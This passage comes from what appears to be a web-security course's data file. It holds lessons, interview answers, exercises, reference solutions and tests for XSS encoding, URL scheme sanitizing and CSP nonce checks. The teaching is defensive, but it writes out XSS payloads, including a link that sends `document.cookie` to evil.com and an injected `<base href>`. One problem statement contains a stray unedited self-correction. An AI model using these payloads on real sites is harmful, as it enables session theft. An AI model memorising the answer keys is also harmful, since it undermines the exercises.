          modelAnswer: "<p>In attribute contexts, attackers need zero angle brackets—only matching quotes (<code>\" onfocus=alert(1)</code>) to inject arbitrary event handlers. Effective XSS prevention pairs <strong>context-aware encoding</strong> (escaping quotes, ampersands, angle brackets, slashes, and control characters) with strict CSP and safe DOM sinks (<code>textContent</code> over <code>innerHTML</code>).</p>"
        },
        {
          targetFirms: "Meta, Vercel, Google",
          question: "Why is inserting untrusted user JSON directly inside a <code>&lt;script&gt;window.__DATA__ = ...&lt;/script&gt;</code> SSR hydration tag dangerous even after <code>JSON.stringify()</code>?",
          whatInterviewerExpects: "<code>JSON.stringify()</code> does NOT escape <code>&lt;/script&gt;</code> or U+2028/U+2029! If a user's bio contains <code>&lt;/script&gt;&lt;script&gt;alert(1)&lt;/script&gt;</code>, the HTML parser closes the hydration script early and executes the injected script.",
          trapToAvoid: "Using raw <code>&lt;script&gt;window.__STATE__ = ${JSON.stringify(data)}&lt;/script&gt;</code> in Next.js/Express SSR.",
          modelAnswer: "<p>The HTML parser scans for <code>&lt;/script&gt;</code> BEFORE the JavaScript engine ever runs, so a string containing <code>\"&lt;/script&gt;&lt;img onerror=...&gt;\"</code> breaks straight out of <code>JSON.stringify()</code>! Always escape <code>&lt;</code> as <code>\\u003c</code> (and <code>&gt;</code>/<code>&amp;</code>) when embedding JSON inside inline <code>&lt;script&gt;</code> tags, or serialize inside a non-executable <code>&lt;script type=\"application/json\"&gt;</code> node.</p>"
        },
        {
          targetFirms: "Shopify, Cloudflare",
          question: "Can uploading a user profile picture as an <code>.svg</code> file trigger Stored XSS, and how do you neutralize it?",
          whatInterviewerExpects: "Yes—SVG is an XML document that supports embedded <code>&lt;script&gt;</code> and <code>onload=</code> attributes when opened directly in a browser tab! Serve user uploads from a separate sandbox domain (<code>googleusercontent.com</code>), force <code>Content-Disposition: attachment</code>, or rasterize/sanitize.",
          trapToAvoid: "Serving raw user-uploaded SVGs inline from your main app origin.",
          modelAnswer: "<p>SVGs are executable XML documents capable of running JavaScript via <code>&lt;script&gt;</code> or <code>&lt;svg onload=...&gt;</code> when navigated directly. Serve all user-uploaded files from an isolated origin domain with <code>Content-Security-Policy: sandbox</code> and <code>X-Content-Type-Options: nosniff</code>.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>escapeHtmlContext(unsafeText, context)</code> where <code>context</code> is <code>'html'</code> or <code>'attr'</code>.</p>
<ul>
  <li>Coerce non-string input via <code>String(unsafeText ?? '')</code>.</li>
  <li>For <code>'html'</code>: replace <code>&amp;</code>→<code>&amp;amp;</code>, <code>&lt;</code>→<code>&amp;lt;</code>, <code>&gt;</code>→<code>&amp;gt;</code>, <code>"</code>→<code>&amp;quot;</code>, <code>'</code>→<code>&amp;#x27;</code>.</li>
  <li>For <code>'attr'</code>: first strip control bytes <code>[\\x00-\\x1f\\x7f]</code>, then perform the 5 HTML replacements PLUS <code>/</code>→<code>&amp;#x2F;</code> and <code>=</code>→<code>&amp;#x3D;</code>.</li>
  <li>Throw/reject invalid context? For unknown context default safely to the stricter <code>'attr'</code> escaping!</li>
</ul>`,
      functionName: 'escapeHtmlContext',
      starterCode: `/**
 * @param {string} unsafeText
 * @param {'html'|'attr'} context
 */
function escapeHtmlContext(unsafeText, context) {
  // Implement OWASP context-aware XSS output encoder
}`,
      referenceSolution: `function escapeHtmlContext(unsafeText, context) {
  let str = String(unsafeText ?? '');
  const isHtmlOnly = context === 'html';
  if (!isHtmlOnly) {
    str = str.replace(/[\\x00-\\x1f\\x7f]/g, '');
  }
  const map = {
    '&': '&amp;',
    '<': '&lt;',
    '>': '&gt;',
    '"': '&quot;',
    "'": '&#x27;'
  };
  if (!isHtmlOnly) {
    map['/'] = '&#x2F;';
    map['='] = '&#x3D;';
  }
  return str.replace(isHtmlOnly ? /[&<>"']/g : /[&<>"'\\/=]/g, ch => map[ch]);
}`,
      hints: [
        'Always replace <code>&amp;</code> simultaneously in a single pass with a regex lookup map (never sequentially, or you double-escape!).',
        'Default unknown contexts fail-safe to stricter attribute escaping.'
      ],
      tests: [
        {
          description: 'Neutralizes script tag payload cleanly in html context',
          input: ['<script>alert("xss")</script>', 'html'],
          expected: '&lt;script&gt;alert(&quot;xss&quot;)&lt;/script&gt;'
        },
        {
          description: 'Prevents attribute breakout and strips control chars in attr context',
          input: ['" onmouseover=alert(\'1\')/\u0007', 'attr'],
          expected: '&quot; onmouseover&#x3D;alert(&#x27;1&#x27;)&#x2F;'
        },
        {
          description: 'Avoids double-encoding ampersands in single regex pass',
          input: ['AT&T < 5', 'html'],
          expected: 'AT&amp;T &lt; 5'
        }
      ]
    },
    {
      id: 'sec-35',
      title: 'URL Scheme Sanitizer & `javascript:` XSS Blocker',
      tier: 'Tier 5: OWASP Web & API Defense Engineering',
      difficulty: 'Beginner',
      xp: 100,
      conceptExplanation: `<h4>Stopping Stored &amp; DOM XSS via <code>&lt;a href&gt;</code> Links</h4>
<p>React escapes text nodes, yet rendering <code>&lt;a href={userWebsite}&gt;</code> remains one of the easiest XSS bypasses in React SPAs! Attackers supply <code>javascript:fetch(...)</code> or obfuscate it against naive prefix checks using leading control bytes/tabs: <code>"\\tjava\\nscript:alert(1)"</code> or protocol-relative open redirects <code>"//evil.com/phish"</code>!</p>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Sanitizing Dynamic External Link URLs Before Open URL Navigation',
        explanation: 'Whenever a Mendix microflow or React Link widget renders a user-supplied profile website URL, explicitly allowlist https:, http:, mailto:, or single-slash relative paths—and fall back to about:blank.'
      },
      interviewQuestion: {
        targetFirms: 'React / Meta, HackerOne, Figma, Notion',
        question: 'Why does React not prevent XSS on <a href={url}>, and how do attackers bypass naive if (!url.startsWith("javascript:")) checks?',
        whatInterviewerExpects: 'React passes string props to href directly; attackers bypass naive prefix checks with whitespace/tabs/control chars (" jav\\tascript:"), mixed case ("JaVaScRiPt:"), data:/vbscript: URIs, or protocol-relative "//evil.com". Use strict scheme allowlisting after stripping control bytes.',
        trapToAvoid: 'Blocklisting javascript: with toLowerCase().startsWith("javascript:") instead of allowlisting safe schemes.',
        modelAnswer: '<p>Blocklists checking <code>!url.startsWith("javascript:")</code> fail trivially against whitespace/control-char obfuscation (<code>"  JaVa\\tScRiPt:"</code>), <code>data:text/html</code>, and <code>vbscript:</code>. Secure sanitization strips ASCII control chars + whitespace obfuscation around schemes, blocks protocol-relative <code>//</code> open redirects, and strictly allowlists <code>https:</code>, <code>http:</code>, <code>mailto:</code>, or clean relative paths starting with a single <code>/</code>.</p>'
      },
      beginnerGuide: [
        "<h4>Why URL Scheme Sanitization Exists</h4>",
        "<p>React automatically protects you when rendering text like <code>&lt;p&gt;{userBio}&lt;/p&gt;</code>. However, React does <strong>NOT</strong> stop you from rendering <code>&lt;a href={userWebsite}&gt;Visit Profile&lt;/a&gt;</code>! If an attacker sets their profile website to <code>javascript:fetch('https://evil.com?c='+document.cookie)</code>, clicking that link executes arbitrary attacker JavaScript in the victim's browser!</p>",
        "<h4>Real-World Bypasses Against Naive Filters</h4>",
        "<p>Checking <code>if (!url.startsWith(\"javascript:\"))</code> fails embarrassingly fast! Attackers bypass naive prefix checks using:</p>",
        "<ul>",
        "  <li><strong>Mixed case:</strong> <code>JaVaScRiPt:alert(1)</code></li>",
        "  <li><strong>Hidden control characters &amp; whitespace:</strong> <code>\"  java\\tscript:alert(1)\"</code> or leading ASCII control bytes (browsers strip tabs/newlines inside URL schemes before executing!).</li>",
        "  <li><strong>Alternative executable/redirect schemes:</strong> <code>data:text/html,...</code>, <code>vbscript:...</code>, or protocol-relative <code>//evil.com</code> open redirects.</li>",
        "</ul>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Strip ASCII control chars (<code>0x00-0x1F</code>, <code>0x7F</code>) &amp; trim whitespace:</strong> Normalize obfuscated inputs exactly how browsers parse them.</li>",
        "  <li><strong>Allow clean single-slash relative paths:</strong> Paths starting with <code>/</code> (and NOT <code>//</code> or <code>/\\</code>) stay safely on your own origin.</li>",
        "  <li><strong>Strictly allowlist safe schemes:</strong> Parse the URL and permit ONLY <code>https:</code>, <code>http:</code>, or <code>mailto:</code>—rejecting <code>javascript:</code>, <code>data:</code>, <code>vbscript:</code>, and <code>file:</code>.</li>",
        "  <li><strong>Fail closed to <code>about:blank</code>:</strong> Never return the untrusted string when validation fails.</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix Link buttons and \"Open URL\" microflow activities bound to user-supplied strings (such as external broker profile links) must run a sanitizing Microflow/Regex check allowing only <code>^https?://</code> before rendering or navigating.",
        inFullStack: "React 18 components wrap dynamic <code>href</code> props inside a shared <code>sanitizeNavigationUrl()</code> helper (since React only logs a deprecation warning in dev rather than blocking <code>javascript:</code> URIs in production!).",
        mentalBridge: "Never build a blocklist of bad URL schemes like <code>javascript:</code>; browsers invent quirks faster than blocklists—allowlist ONLY <code>https:</code>, <code>http:</code>, <code>mailto:</code>, and single-slash relative routes."
      },
      realtimeExample: {
        title: "NexusTrade Safe External Link React Component",
        scenario: "Traders can attach research links to shared watchlists on NexusTrade; the React UI sanitizes every URL before passing it to <code>&lt;a href&gt;</code> and enforces <code>rel=\"noopener noreferrer\"</code>.",
        code: [
          "const SAFE_PROTOCOLS = new Set(['https:', 'http:', 'mailto:']);",
          "",
          "export function sanitizeHref(raw) {",
          "  if (typeof raw !== 'string') return 'about:blank';",
          "  const cleaned = raw.replace(/[\\u0000-\\u001F\\u007F]/g, '').trim();",
          "  if (!cleaned) return 'about:blank';",
          "  if (cleaned.startsWith('/') && !cleaned.startsWith('//') && !cleaned.startsWith('/\\\\')) {",
          "    return cleaned;",
          "  }",
          "  try {",
          "    const parsed = new URL(cleaned);",
          "    return SAFE_PROTOCOLS.has(parsed.protocol) ? cleaned : 'about:blank';",
          "  } catch {",
          "    return 'about:blank';",
          "  }",
          "}",
          "",
          "// React usage: <a href={sanitizeHref(item.url)} target=\"_blank\" rel=\"noopener noreferrer\">"
        ].join('\n'),
        walkthrough: "Stripping ASCII control characters neutralizes tab/newline obfuscation like <code>java\\tscript:</code>, blocking <code>//</code> and <code>/\\</code> stops protocol-relative open redirects, and parsing with <code>new URL()</code> verifies the exact scheme allowlist."
      },
      interviewQuestions: [
        {
          targetFirms: "React / Meta, HackerOne, Figma, Notion",
          question: "Why does React not prevent XSS on <a href={url}>, and how do attackers bypass naive if (!url.startsWith(\"javascript:\")) checks?",
          whatInterviewerExpects: "React passes string props to href directly; attackers bypass naive prefix checks with whitespace/tabs/control chars (\" jav\\tascript:\"), mixed case (\"JaVaScRiPt:\"), data:/vbscript: URIs, or protocol-relative \"//evil.com\". Use strict scheme allowlisting after stripping control bytes.",
          trapToAvoid: "Blocklisting javascript: with toLowerCase().startsWith(\"javascript:\") instead of allowlisting safe schemes.",
          modelAnswer: "<p>Blocklists checking <code>!url.startsWith(\"javascript:\")</code> fail trivially against whitespace/control-char obfuscation (<code>\"  JaVa\\tScRiPt:\"</code>), <code>data:text/html</code>, and <code>vbscript:</code>. Secure sanitization strips ASCII control chars + whitespace obfuscation around schemes, blocks protocol-relative <code>//</code> open redirects, and strictly allowlists <code>https:</code>, <code>http:</code>, <code>mailto:</code>, or clean relative paths starting with a single <code>/</code>.</p>"
        },
        {
          targetFirms: "React / Meta, HackerOne, Figma",
          question: "Why does <code>//evil.com</code> or <code>/\\evil.com</code> bypass a naive relative-path check like <code>url.startsWith(\"/\")</code>?",
          whatInterviewerExpects: "Browsers treat <code>//evil.com</code> as a protocol-relative URL inheriting the current page's <code>https:</code> scheme and navigating straight to <code>evil.com</code>! Some browsers also normalize <code>/\\</code> into <code>//</code>.",
          trapToAvoid: "Checking only <code>url.startsWith(\"/\")</code> for safe relative redirects.",
          modelAnswer: "<p>A URL starting with <code>//evil.com</code> is a <strong>protocol-relative URL</strong> that navigates off-site to <code>https://evil.com</code>, and browsers normalize backslashes in <code>/\\evil.com</code> into <code>//evil.com</code>! Always require <code>startsWith(\"/\")</code> AND reject <code>//</code> and <code>/\\</code>.</p>"
        },
        {
          targetFirms: "Notion, Vercel",
          question: "Why might URL-decoding inside a sanitizer BEFORE checking the protocol open an XSS bypass if React or the browser decodes differently?",
          whatInterviewerExpects: "Double-decoding or decoding <code>%3A</code> before protocol inspection can turn inert strings into schemes, or fail when browsers parse raw <code>:</code> differently from encoded <code>%3A</code>; check control-char-stripped raw scheme cleanly with standard <code>URL()</code>.",
          trapToAvoid: "Writing custom regexes after multiple <code>decodeURIComponent()</code> passes.",
          modelAnswer: "<p>Browsers do NOT percent-decode the URL scheme before deciding protocol execution, whereas stripping control bytes and parsing with the WHATWG <code>URL</code> parser matches actual browser navigation behavior accurately without introducing double-decode differentials.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>sanitizeNavigationUrl(rawUrl)</code>.</p>
<ul>
  <li>Coerce input; strip ASCII control characters <code>[\\x00-\\x1f\\x7f]</code> and trim leading/trailing whitespace.</li>
  <li>If empty or starts with <code>//</code> or <code>/\\\\</code> → block as <code>{ safe: false, sanitizedUrl: 'about:blank', reason: 'PROTOCOL_RELATIVE_OR_EMPTY' }</code>.</li>
  <li>If relative path starting with single <code>/</code> (and containing no <code>:</code> before first non-path, wait: relative starting with <code>/</code> already cannot have scheme since first char is <code>/</code>!) or <code>#</code> → safe!</li>
  <li>Otherwise extract scheme matching <code>/^([a-zA-Z][a-zA-Z0-9+.-]*):/</code> (case-insensitive): permit ONLY <code>http</code>, <code>https</code>, <code>mailto</code>. Any other scheme (e.g. <code>javascript:</code>, <code>data:</code>, <code>vbscript:</code>) → return <code>{ safe: false, sanitizedUrl: 'about:blank', reason: 'DANGEROUS_SCHEME_BLOCKED' }</code>. Relative paths without scheme or <code>:</code> → safe!</li>
</ul>`,
      functionName: 'sanitizeNavigationUrl',
      starterCode: `/**
 * @param {string} rawUrl
 */
function sanitizeNavigationUrl(rawUrl) {
  // Implement strict allowlist URL scheme sanitizer
}`,
      referenceSolution: `function sanitizeNavigationUrl(rawUrl) {
  const cleaned = String(rawUrl ?? '').replace(/[\\x00-\\x1f\\x7f]/g, '').trim();
  if (!cleaned || cleaned.startsWith('//') || cleaned.startsWith('/\\\\')) {
    return { safe: false, sanitizedUrl: 'about:blank', reason: 'PROTOCOL_RELATIVE_OR_EMPTY' };
  }
  if (cleaned.startsWith('/') || cleaned.startsWith('#')) {
    return { safe: true, sanitizedUrl: cleaned, reason: 'SAFE_URL' };
  }
  const schemeMatch = cleaned.match(/^([a-zA-Z][a-zA-Z0-9+.-]*):/);
  if (schemeMatch) {
    const scheme = schemeMatch[1].toLowerCase();
    if (scheme === 'https' || scheme === 'http' || scheme === 'mailto') {
      return { safe: true, sanitizedUrl: cleaned, reason: 'SAFE_URL' };
    }
    return { safe: false, sanitizedUrl: 'about:blank', reason: 'DANGEROUS_SCHEME_BLOCKED' };
  }
  if (cleaned.includes(':')) {
    return { safe: false, sanitizedUrl: 'about:blank', reason: 'DANGEROUS_SCHEME_BLOCKED' };
  }
  return { safe: true, sanitizedUrl: cleaned, reason: 'SAFE_URL' };
}`,
      hints: [
        'Strip control characters (<code>\\t</code>, <code>\\n</code>, <code>\\r</code>, <code>\\0</code>) BEFORE inspecting the scheme!',
        'Block protocol-relative URLs (<code>//evil.com</code>) and reject everything outside <code>http</code>, <code>https</code>, <code>mailto</code>, or safe relative routes.'
      ],
      tests: [
        {
          description: 'Blocks control-char and mixed-case obfuscated javascript: XSS URI',
          input: ['  \tJaVa\nScRiPt:alert(document.cookie)'],
          expected: { safe: false, sanitizedUrl: 'about:blank', reason: 'DANGEROUS_SCHEME_BLOCKED' }
        },
        {
          description: 'Blocks protocol-relative // open redirect',
          input: ['//attacker.evil.com/login'],
          expected: { safe: false, sanitizedUrl: 'about:blank', reason: 'PROTOCOL_RELATIVE_OR_EMPTY' }
        },
        {
          description: 'Permits clean https links and single-slash relative app paths',
          input: ['https://docs.nexustrade.io/api'],
          expected: { safe: true, sanitizedUrl: 'https://docs.nexustrade.io/api', reason: 'SAFE_URL' }
        }
      ]
    },
    {
      id: 'sec-36',
      title: 'Content Security Policy (CSP Level 3) Script Evaluator',
      tier: 'Tier 5: OWASP Web & API Defense Engineering',
      difficulty: 'Hard',
      xp: 175,
      conceptExplanation: `<h4>How CSP Nonces &amp; <code>'strict-dynamic'</code> Defeat Host-Allowlist Bypasses</h4>
<p>Traditional host-allowlist CSPs (<code>script-src 'self' https://cdn.jsdelivr.net</code>) repeatedly fail in bug bounties because allowlisted CDNs host JSONP gadgets or older AngularJS libraries that let injected HTML run arbitrary JS! <strong>CSP Level 3</strong> replaces domain allowlists with cryptographic per-response <strong>nonces</strong> + <code>'strict-dynamic'</code>:</p>
<ul>
  <li>When a <code>'nonce-...'</code> or <code>'strict-dynamic'</code> token is present, browsers automatically <strong>ignore <code>'unsafe-inline'</code></strong> (preserving clean fallback for legacy browsers while blocking inline XSS!).</li>
  <li>Under <code>'strict-dynamic'</code>, host allowlists (<code>https://cdn...</code>, <code>'self'</code>) are ignored—trust flows solely from an explicit matching nonce OR dynamic script loading initiated by an already-trusted script (<code>parserInserted: false</code>)!</li>
</ul>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Locking Down HTTP Response Headers for Enterprise Mendix Portals',
        explanation: 'Hardening Mendix Cloud or BFF deployments requires replacing permissive unsafe-inline / unsafe-eval script policies with nonce-based CSP headers blocking inline XSS gadget execution.'
      },
      interviewQuestion: {
        targetFirms: 'Google (CSP Authors), Dropbox, Cloudflare, Stripe',
        question: 'Why does Google recommend nonce-based CSP with strict-dynamic over domain allowlists, and what happens to unsafe-inline when a nonce is present?',
        whatInterviewerExpects: 'Domain allowlists are easily bypassed via JSONP/Angular gadgets on trusted CDNs and require constant maintenance; strict-dynamic propagates trust exclusively from cryptographically random per-request nonces to dynamically loaded child scripts while making browsers ignore unsafe-inline.',
        trapToAvoid: 'Thinking unsafe-inline stays active alongside nonce-abc in CSP Level 3 browsers (in CSP2/3, any nonce or hash neutralizes unsafe-inline!).',
        modelAnswer: '<p>Host allowlists break under JSONP endpoints and hosted framework gadgets on major CDNs. <strong>Nonce + <code>\'strict-dynamic\'</code></strong> checks cryptographic per-response nonces on initial <code>&lt;script&gt;</code> tags and lets them dynamically bootstrap dependencies, while ignoring both host allowlists and <code>\'unsafe-inline\'</code> in modern browsers.</p>'
      },
      beginnerGuide: [
        "<h4>Why Content Security Policy (CSP Level 3) Exists</h4>",
        "<p>Even with React auto-escaping and strict code reviews, one accidental <code>dangerouslySetInnerHTML</code> or compromised third-party npm widget can inject a malicious <code>&lt;script&gt;</code> tag onto your page. <strong>CSP</strong> is your browser-enforced seat belt: an HTTP response header telling Chrome/Safari \"ONLY execute scripts that carry today's secret cryptographic nonce!\"</p>",
        "<h4>Why Old Host-Allowlist CSPs Kept Failing</h4>",
        "<p>Early CSPs listed allowed domains like <code>script-src 'self' https://cdn.jsdelivr.net</code>. Attackers bypassed them effortlessly using JSONP callbacks or hosted Angular templates already sitting on those trusted CDNs! Modern <strong>CSP Level 3</strong> uses unguessable per-request <code>'nonce-...'</code> tokens plus <code>'strict-dynamic'</code>.</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Generate a fresh 128-bit random nonce per HTTP response:</strong> Never reuse a static nonce across requests (or attackers just copy it!).</li>",
        "  <li><strong>Attach <code>'nonce-&lt;val&gt;'</code> and <code>'strict-dynamic'</code> to <code>script-src</code>:</strong> Any <code>&lt;script nonce=\"...\"&gt;</code> matching the header is trusted AND allowed to load child chunks dynamically.</li>",
        "  <li><strong>Browsers automatically ignore <code>'unsafe-inline'</code> when a nonce exists:</strong> Modern CSP2/3 browsers treat <code>'unsafe-inline'</code> only as a fallback for ancient browsers.</li>",
        "  <li><strong>Fallback to <code>default-src</code> when <code>script-src</code> is absent:</strong> Always block <code>unsafe-eval</code> and arbitrary inline event handlers (<code>onclick=...</code>).</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix Cloud defaults often omit strict nonce-based CSPs unless configured via custom HTTP response header rules or a reverse proxy/WAF. Hardening Mendix portals means stripping <code>unsafe-eval</code>/<code>unsafe-inline</code> and testing Dojo/React client bundles against strict directives.",
        inFullStack: "Next.js Middleware generates a fresh <code>crypto.randomUUID()</code> / 16-byte Base64 nonce per SSR request, forwards it via <code>x-nonce</code> header to RSC layouts, and emits <code>script-src 'nonce-...' 'strict-dynamic'</code>.",
        mentalBridge: "Think of CSP Nonces like a stamped VIP wristband issued fresh at the door on every page load: an injected XSS script tag has no wristband, so the browser refuses to run it."
      },
      realtimeExample: {
        title: "NexusTrade Next.js Edge Middleware Nonce CSP Generator",
        scenario: "On every page request to NexusTrade, Next.js Edge Middleware mints a cryptographically random CSP nonce so legitimate React hydration scripts run while injected inline XSS payloads are blocked by the browser.",
        code: [
          "import { NextResponse } from 'next/server';",
          "",
          "export function middleware(request) {",
          "  const nonce = Buffer.from(crypto.randomUUID()).toString('base64');",
          "  const csp = [",
          "    \"default-src 'self'\",",
          "    `script-src 'self' 'nonce-${nonce}' 'strict-dynamic'`,",
          "    \"object-src 'none'\",",
          "    \"base-uri 'self'\",",
          "    \"frame-ancestors 'none'\"",
          "  ].join('; ');",
          "",
          "  const headers = new Headers(request.headers);",
          "  headers.set('x-nonce', nonce);",
          "  const res = NextResponse.next({ request: { headers } });",
          "  res.headers.set('Content-Security-Policy', csp);",
          "  return res;",
          "}"
        ].join('\n'),
        walkthrough: "Notice three essential companion directives alongside <code>script-src</code>: <code>object-src 'none'</code> blocks Flash/plugin gadgets, <code>base-uri 'self'</code> stops attackers from hijacking relative script URLs via an injected <code>&lt;base href&gt;</code> tag, and <code>frame-ancestors 'none'</code> replaces legacy <code>X-Frame-Options</code> against clickjacking."
      },
      interviewQuestions: [
        {
          targetFirms: "Google (CSP Authors), Dropbox, Cloudflare, Stripe",
          question: "Why does Google recommend nonce-based CSP with strict-dynamic over domain allowlists, and what happens to unsafe-inline when a nonce is present?",
          whatInterviewerExpects: "Domain allowlists are easily bypassed via JSONP/Angular gadgets on trusted CDNs and require constant maintenance; strict-dynamic propagates trust exclusively from cryptographically random per-request nonces to dynamically loaded child scripts while making browsers ignore unsafe-inline.",
          trapToAvoid: "Thinking unsafe-inline stays active alongside nonce-abc in CSP Level 3 browsers (in CSP2/3, any nonce or hash neutralizes unsafe-inline!).",
          modelAnswer: "<p>Host allowlists break under JSONP endpoints and hosted framework gadgets on major CDNs. <strong>Nonce + <code>'strict-dynamic'</code></strong> checks cryptographic per-response nonces on initial <code>&lt;script&gt;</code> tags and lets them dynamically bootstrap dependencies, while ignoring both host allowlists and <code>'unsafe-inline'</code> in modern browsers.</p>"
        },
        {
          targetFirms: "Google, Dropbox, Cloudflare",
          question: "Why must a strict CSP include <code>base-uri 'none'</code> (or <code>'self'</code>) and <code>object-src 'none'</code> even when using <code>script-src 'nonce-...'</code>?",
          whatInterviewerExpects: "Without <code>base-uri</code>, an HTML injection can insert <code>&lt;base href=\"https://evil.com/\"&gt;</code> and hijack relative <code>&lt;script nonce=\"...\" src=\"/app.js\"&gt;</code> tags that already carry the valid nonce! Without <code>object-src 'none'</code>, legacy <code>&lt;object&gt;</code>/<code>&lt;embed&gt;</code> elements can still execute scripts.",
          trapToAvoid: "Setting ONLY <code>script-src</code> and leaving <code>base-uri</code> and <code>object-src</code> unrestricted.",
          modelAnswer: "<p>If HTML injection occurs above a legitimate <code>&lt;script nonce=\"xyz\" src=\"/bundle.js\"&gt;</code>, injecting <code>&lt;base href=\"https://evil.com/\"&gt;</code> redirects that valid nonced script tag to load <code>https://evil.com/bundle.js</code>! Locking <code>base-uri 'self'</code> and <code>object-src 'none'</code> closes both bypasses.</p>"
        },
        {
          targetFirms: "Stripe, Vercel",
          question: "How do you roll out a strict Nonce CSP on a large legacy production app without accidentally breaking checkout or analytics?",
          whatInterviewerExpects: "Deploy using <code>Content-Security-Policy-Report-Only</code> first with a <code>report-to</code> / <code>report-uri</code> collector, inspect violation telemetry across real traffic, eliminate inline handlers/<code>eval</code>, and flip to enforcing mode gradually.",
          trapToAvoid: "Enabling an enforcing strict CSP in production cold without testing via <code>Report-Only</code>.",
          modelAnswer: "<p>Start with <code>Content-Security-Policy-Report-Only</code> wired to a violation reporting endpoint (<code>report-to</code>). That collects real browser violations across third-party widgets without blocking users—allowing you to migrate inline scripts to nonces before switching to enforcement.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>evaluateCspHeader(cspHeader, scriptTag)</code>.</p>
<ul>
  <li><code>scriptTag</code>: <code>{ src?: string, nonce?: string, parserInserted?: boolean, pageOrigin: string }</code></li>
  <li>Parse semicolon-separated directives (<code>default-src</code>, <code>script-src</code>); pick <code>script-src</code> tokens if defined else <code>default-src</code> (if neither exists, return <code>{ allowed: true, reason: 'NO_CSP_RESTRICTION' }</code>).</li>
  <li>Detect directive capabilities: nonces (<code>'nonce-...'</code>), <code>hasStrictDynamic</code> (<code>'strict-dynamic'</code>), <code>hasUnsafeInline</code> (<code>'unsafe-inline'</code>), and host/<code>'self'</code> tokens.</li>
  <li>Evaluation rules:
    <ol>
      <li>If <code>scriptTag.nonce</code> matches a directive <code>'nonce-' + scriptTag.nonce</code> → <code>{ allowed: true, reason: 'NONCE_MATCH' }</code>.</li>
      <li>If inline (<code>!scriptTag.src</code>): allow ONLY if <code>hasUnsafeInline &amp;&amp; !hasAnyNonce &amp;&amp; !hasStrictDynamic</code> (else <code>'INLINE_BLOCKED_BY_CSP'</code>).</li>
      <li>If external (<code>scriptTag.src</code>):
        <ul>
          <li>If <code>hasStrictDynamic</code>: allow ONLY if <code>scriptTag.parserInserted === false</code> (<code>'STRICT_DYNAMIC_TRUSTED_CHILD'</code>), else block with <code>'STRICT_DYNAMIC_REQUIRES_NONCE'</code>.</li>
          <li>Otherwise check host allowlist: allow if token is <code>'*'</code>, or (token is <code>"'self'"</code> and <code>scriptTag.src.startsWith('/') || scriptTag.src.startsWith(scriptTag.pageOrigin + '/')</code>), or <code>scriptTag.src.startsWith(token)</code> → <code>'HOST_ALLOWLIST_MATCH'</code>; else <code>'SCRIPT_SRC_BLOCKED'</code>.</li>
        </ul>
      </li>
    </ol>
  </li>
</ul>`,
      functionName: 'evaluateCspHeader',
      starterCode: `/**
 * @param {string} cspHeader
 * @param {{ src?: string, nonce?: string, parserInserted?: boolean, pageOrigin: string }} scriptTag
 */
function evaluateCspHeader(cspHeader, scriptTag) {
  // Implement CSP Level 3 script-src evaluator
}`,
      referenceSolution: `function evaluateCspHeader(cspHeader, scriptTag) {
  const directives = {};
  for (const part of String(cspHeader || '').split(';')) {
    const tokens = part.trim().split(/\\s+/).filter(Boolean);
    if (tokens.length > 0) directives[tokens[0].toLowerCase()] = tokens.slice(1);
  }
  const tokens = directives['script-src'] || directives['default-src'];
  if (!tokens) return { allowed: true, reason: 'NO_CSP_RESTRICTION' };

  const nonces = new Set();
  let hasStrictDynamic = false;
  let hasUnsafeInline = false;
  const hostTokens = [];

  for (const t of tokens) {
    if (t.startsWith("'nonce-") && t.endsWith("'")) {
      nonces.add(t.slice(7, -1));
    } else if (t === "'strict-dynamic'") {
      hasStrictDynamic = true;
    } else if (t === "'unsafe-inline'") {
      hasUnsafeInline = true;
    } else if (!t.startsWith("'sha")) {
      hostTokens.push(t);
    }
  }

  if (scriptTag.nonce && nonces.has(scriptTag.nonce)) {
    return { allowed: true, reason: 'NONCE_MATCH' };
  }

  if (!scriptTag.src) {
    if (hasUnsafeInline && nonces.size === 0 && !hasStrictDynamic) {
      return { allowed: true, reason: 'UNSAFE_INLINE_MATCH' };
    }
    return { allowed: false, reason: 'INLINE_BLOCKED_BY_CSP' };
  }

  if (hasStrictDynamic) {
    if (scriptTag.parserInserted === false) {
      return { allowed: true, reason: 'STRICT_DYNAMIC_TRUSTED_CHILD' };
    }
    return { allowed: false, reason: 'STRICT_DYNAMIC_REQUIRES_NONCE' };
  }

  for (const h of hostTokens) {
    if (h === '*') return { allowed: true, reason: 'HOST_ALLOWLIST_MATCH' };
    if (h === "'self'" && (scriptTag.src.startsWith('/') || scriptTag.src.startsWith(scriptTag.pageOrigin + '/'))) {
      return { allowed: true, reason: 'HOST_ALLOWLIST_MATCH' };
    }
    if (h !== "'none'" && !h.startsWith("'") && scriptTag.src.startsWith(h)) {
      return { allowed: true, reason: 'HOST_ALLOWLIST_MATCH' };
    }
  }
  return { allowed: false, reason: 'SCRIPT_SRC_BLOCKED' };
}`,
      hints: [
        'In CSP Level 3, presence of any <code>nonce-</code> or <code>strict-dynamic</code> automatically neutralizes <code>unsafe-inline</code>.',
        'Under <code>strict-dynamic</code>, static parser-inserted external scripts MUST present a valid nonce even if their host matches a legacy domain!'
      ],
      tests: [
        {
          description: 'Blocks injected inline script when nonce overrides unsafe-inline fallback',
          input: [
            "script-src 'nonce-xyz123' 'unsafe-inline' 'strict-dynamic'",
            { pageOrigin: 'https://app.nexustrade.io', parserInserted: true }
          ],
          expected: { allowed: false, reason: 'INLINE_BLOCKED_BY_CSP' }
        },
        {
          description: 'Rejects un-nonced parser-inserted external script under strict-dynamic even from same origin',
          input: [
            "script-src 'nonce-xyz123' 'strict-dynamic' 'self'",
            { src: 'https://app.nexustrade.io/widget.js', pageOrigin: 'https://app.nexustrade.io', parserInserted: true }
          ],
          expected: { allowed: false, reason: 'STRICT_DYNAMIC_REQUIRES_NONCE' }
        },
        {
          description: 'Approves inline script bearing matching cryptographic nonce',
          input: [
            "default-src 'none'; script-src 'nonce-xyz123' 'strict-dynamic'",
            { nonce: 'xyz123', pageOrigin: 'https://app.nexustrade.io', parserInserted: true }
          ],
          expected: { allowed: true, reason: 'NONCE_MATCH' }
        }
      ]
    },
